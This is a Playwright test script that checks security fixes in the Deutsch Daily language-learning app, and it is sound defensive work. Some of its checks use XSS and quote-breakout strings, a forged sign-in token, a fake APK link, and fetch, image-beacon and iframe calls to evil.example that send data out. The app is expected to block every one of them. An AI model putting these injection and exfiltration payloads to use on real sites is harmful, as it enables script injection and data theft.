#!/usr/bin/env python3
"""Security fixes from the audit (content v47): safe quoting in onclick, Google sign-in link only after tapping Google,
fixed APK download link, leaderboard retry after a refused save."""
import asyncio
import base64
import json
import pathlib
import time

from playwright.async_api import async_playwright

URL = (pathlib.Path(__file__).resolve().parent.parent / "build" / "index.html").as_uri()
APK = """window.__open=[];window.__g=0;window.AndroidApp={setDark(){},appInfo(){return JSON.stringify({versionName:'1.3.0',versionCode:6})},
  checkUpdates(){},reloadApp(){},openUrl(u){__open.push(u)},googleSignIn(){__g++},shareData(t,x){window.__shared=[t,x];return true}};window.__noWelcome=1;window.__noFun=1;
  window.__csp=[];document.addEventListener('securitypolicyviolation',e=>__csp.push(e.violatedDirective+' '+e.blockedURI));"""
CALLS = {"idp": 0, "commit": 0, "commitStatus": 200, "deleted": [], "accDelete": 0, "patch": 0}
def jwt(auth_time):
    b = lambda o: base64.urlsafe_b64encode(json.dumps(o).encode()).decode().rstrip("=")
    return b({"alg": "RS256"}) + "." + b({"user_id": "g1", "auth_time": int(auth_time)}) + ".sig"
async def handle(route):
    url = route.request.url
    if "accounts:signInWithIdp" in url:
        CALLS["idp"] += 1
        return await route.fulfill(status=200, content_type="application/json", body=json.dumps({"idToken": jwt(time.time()), "refreshToken": "rf-g1", "expiresIn": "3600", "localId": "g1", "email": "x@y.de", "displayName": "X"}))
    if ":commit" in url:
        CALLS["commit"] += 1
        return await route.fulfill(status=CALLS["commitStatus"], content_type="application/json", body="{}")
    if "accounts:delete" in url: CALLS["accDelete"] += 1; return await route.fulfill(status=200, content_type="application/json", body="{}")
    if "firestore.googleapis.com" in url and route.request.method == "DELETE": CALLS["deleted"].append(url.split("/documents/")[1]); return await route.fulfill(status=200, content_type="application/json", body="{}")
    if "firestore.googleapis.com" in url and route.request.method == "PATCH": CALLS["patch"] += 1
    if "googleapis.com" in url: return await route.fulfill(status=404, content_type="application/json", body='{"error":{"code":404}}')
    await route.continue_()
async def main():
    fails = []
    def check(name, cond): print(("✓ " if cond else "✗ ") + name); cond or fails.append(name)
    async with async_playwright() as p:
        b = await p.chromium.launch(channel="chrome", args=["--no-sandbox"])
        ctx = await b.new_context(viewport={"width": 393, "height": 852}); await ctx.add_init_script(APK); await ctx.route("**/*", handle)
        pg = await ctx.new_page(); errs = []; pg.on("pageerror", lambda e: errs.append(str(e)))
        await pg.goto(URL); await pg.evaluate("FIREBASE.apiKey='k'; FIREBASE.projectId='p'; FIREBASE.webClientId='c'; render()"); await pg.wait_for_timeout(300)

        # ---- 1. text inside onclick can't break out (quotes, backslashes, HTML)
        nasty = ["geht's", "a\\'b", 'say "hi"', "x\\", "</button><img src=x onerror=window.__pwn=1>", "'); window.__pwn=1; ('"]
        got = await pg.evaluate("""list => list.map(s => { const d = document.createElement('div'); d.innerHTML = `<button onclick="window.__got=${jsq(s)}">x</button>`;
            document.body.appendChild(d); d.firstChild.click(); d.remove(); return window.__got; })""", nasty)
        check("jsq: every nasty text arrives unchanged in onclick", got == nasty)
        check("no injected code ran", not await pg.evaluate("window.__pwn"))
        check("esc() escapes the single quote too", await pg.evaluate("esc(\"a'b\")") == "a&#39;b")
        # a story word with an apostrophe: the 🔊 button and the dictionary button still work
        code = await pg.evaluate("""(() => { const d = document.createElement('div'); d.innerHTML = `<button onclick="speakDe(${jsq("geht's")})">x</button>`; return d.firstChild.getAttribute('onclick'); })()""")
        check("word with an apostrophe reaches speakDe unchanged", code == 'speakDe("geht\'s")')

        # ---- 2. Google sign-in link from outside is ignored
        await pg.evaluate("onGoogleToken('attacker-token')"); await pg.wait_for_timeout(400)
        check("token without tapping Google: ignored, no sign-in", CALLS["idp"] == 0 and await pg.evaluate("!SES"))
        check("user sees why", "Sign-in link ignored" in await pg.locator(".toast").inner_text())
        await pg.evaluate("localStorage.setItem('dd_gstart', String(Date.now() - 11 * 60 * 1000)); onGoogleToken('late-token')"); await pg.wait_for_timeout(400)
        check("token more than 10 minutes after tapping Google: ignored", CALLS["idp"] == 0)
        await pg.evaluate("authSheet('in')"); await pg.wait_for_timeout(200)
        await pg.evaluate("googleStart()"); check("tapping Google opens the Google sign-in", await pg.evaluate("__g") == 1)
        await pg.evaluate("onGoogleToken('good-token')"); await pg.wait_for_timeout(800)
        check("token right after tapping Google: signed in", CALLS["idp"] == 1 and await pg.evaluate("!!SES && SES.uid === 'g1'"))
        await pg.evaluate("onGoogleToken('second-token')"); await pg.wait_for_timeout(400)
        check("a second token is not accepted (only once per tap)", CALLS["idp"] == 1)

        # ---- 3. APK update always opens the official download link
        await pg.evaluate("STACK=[{s:'home',tab:'learn'}]; render(); showUpdateBanner('apk', '1.4.0', 'https://evil.example/fake.apk', 7, true, 'notes')"); await pg.wait_for_timeout(400)
        await pg.click("#uYes"); await pg.wait_for_timeout(200)
        opened = await pg.evaluate("__open")
        check("update button opens the official APK link, not the one from version.json", opened[-1:] == ["https://abrarkhan009.github.io/deutsch-daily/download/DeutschDaily.apk"])

        # ---- 4. refused leaderboard save is tried again later
        CALLS["commitStatus"] = 403
        await pg.evaluate("ST.lbShowAt = Date.now(); S().lbShow = true; CLOUD.pulled = true; LB_RETRY && clearTimeout(LB_RETRY); LB_RETRY = null; lbPush()"); await pg.wait_for_timeout(600)
        check("refused leaderboard save → tried again a minute later", await pg.evaluate("LB_RETRY !== null"))
        CALLS["commitStatus"] = 200

        # ---- 5. username accounts get an address nobody can receive mail at (deutschdaily.app belongs to someone else)
        check("username → address under the app's own Firebase domain", await pg.evaluate("toAuthEmail('Ali_K')") == "ali_k@users.deutsch-daily-525aa.web.app")
        check("old username domain still recognised", await pg.evaluate("isUsernameEmail('x@users.deutschdaily.app') && isUsernameEmail('x@users.deutsch-daily-525aa.web.app') && !isUsernameEmail('x@gmail.com')"))
        check("admin = developer's account IDs, not an email", await pg.evaluate("SES.email = 'engrabrar1990@gmail.com'; SES.verified = true; !isAdminUser()"))

        # ---- 6. download my data
        await pg.evaluate("navTo('settings')"); await pg.wait_for_timeout(300)
        await pg.locator("button", has_text="Download my data").click(); await pg.wait_for_timeout(1000)
        data = json.loads(await pg.evaluate("EXPORT_TEXT"))
        check("data download: this phone's progress, the account and the online data", "onThisPhone" in data and data["account"]["id"] == "g1" and "online" in data and "error" not in data["online"])
        await pg.locator(".sheet button", has_text="Share / save").click(); await pg.wait_for_timeout(200)
        shared = await pg.evaluate("window.__shared")
        check("Share / save hands the JSON to Android's share menu", shared and json.loads(shared[1])["account"]["id"] == "g1")
        await pg.evaluate("closeSheet(true)")

        # ---- 7. delete my account
        await pg.evaluate("SES.idToken = 'x.' + btoa(JSON.stringify({auth_time: Math.floor(Date.now() / 1000) - 3600})) + '.y'; SES.exp = Date.now() + 3e6; render()")
        await pg.locator("button", has_text="Delete account").click(); await pg.wait_for_timeout(300)
        check("delete asks first and says it can't be undone", "can't be undone" in await pg.locator(".sheet").inner_text())
        await pg.click("#delGo"); await pg.wait_for_timeout(500)
        check("signed in long ago: asked to sign in again, nothing deleted", "sign in again" in await pg.locator("#delErr").inner_text() and not CALLS["deleted"] and not CALLS["accDelete"])
        await pg.evaluate(f"SES.idToken = {json.dumps(jwt(time.time()))}"); before = (CALLS["commit"], CALLS["patch"])
        await pg.click("#delGo"); await pg.wait_for_timeout(800)
        check("leaderboard entry and online progress deleted", sorted(CALLS["deleted"]) == ["leaderboard/g1", "users/g1"])
        check("account deleted and signed out", CALLS["accDelete"] == 1 and await pg.evaluate("SES === null"))
        await pg.wait_for_timeout(4500)
        check("nothing saved online again afterwards", (CALLS["commit"], CALLS["patch"]) == before)
        check("progress on this phone stays", await pg.evaluate("Object.keys(ST.learned).length >= 0 && !!localStorage.getItem('dd_state_v1')"))

        # ---- 8. Content-Security-Policy: only the app's own servers, no frames
        check("normal use caused no policy violation", await pg.evaluate("__csp.length") == 0 or print(await pg.evaluate("__csp")))
        blocked = await pg.evaluate("""fetch('https://evil.example/steal?t=1').then(() => 'sent', () => 'blocked')""")
        check("sending data to another server is blocked", blocked == "blocked")
        await pg.evaluate("""new Image().src = 'https://evil.example/p.gif'; const f = document.createElement('iframe'); f.src = 'https://evil.example/'; document.body.appendChild(f)"""); await pg.wait_for_timeout(500)
        v = await pg.evaluate("__csp")
        check("image beacons and frames to other servers are blocked", any(x.startswith("img-src") for x in v) and any(x.startswith("frame-src") for x in v) and any(x.startswith("connect-src") for x in v))
        check("no JS errors", not errs)
        await b.close()
    print("\n" + ("ALL PASSED" if not fails else "FAILED: " + ", ".join(fails))); raise SystemExit(1 if fails else 0)
asyncio.run(main())
